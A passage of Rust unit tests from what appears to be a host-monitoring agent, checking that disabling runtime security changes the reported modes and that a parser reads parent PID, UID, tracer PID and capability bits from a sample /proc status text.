        assert_eq!(snap.host_metrics.uptime_secs, 3600);

        let disabled = ObserveConfig {
            ebpf_flows: false,
            runtime_security: RuntimeSecurityConfig {
                enabled: false,
                ..Default::default()
            },
            ..Default::default()
        };
        collector.update_config(disabled);
        let snap2 = collector.collect("edge-1", "km-1234", &status, 0, 0, 0);
        assert_eq!(snap2.collector_mode, "disabled");
        assert_eq!(snap2.security_mode, "disabled");
        assert!(!snap2.ebpf_active);
    }

    #[test]
    fn parses_proc_status_fields() {
        let raw = "Name:\tapp\nPPid:\t120\nUid:\t1000\t0\t0\t0\nTracerPid:\t4321\nCapEff:\t0000000000280000\n";
        let fields = parse_proc_status(raw);
        assert_eq!(fields.ppid, 120);
        assert_eq!(fields.uid, 0);
        assert_eq!(fields.tracer_pid, 4321);
        assert_eq!(fields.cap_eff, CAP_SYS_ADMIN_BIT | CAP_SYS_PTRACE_BIT);
    }
}
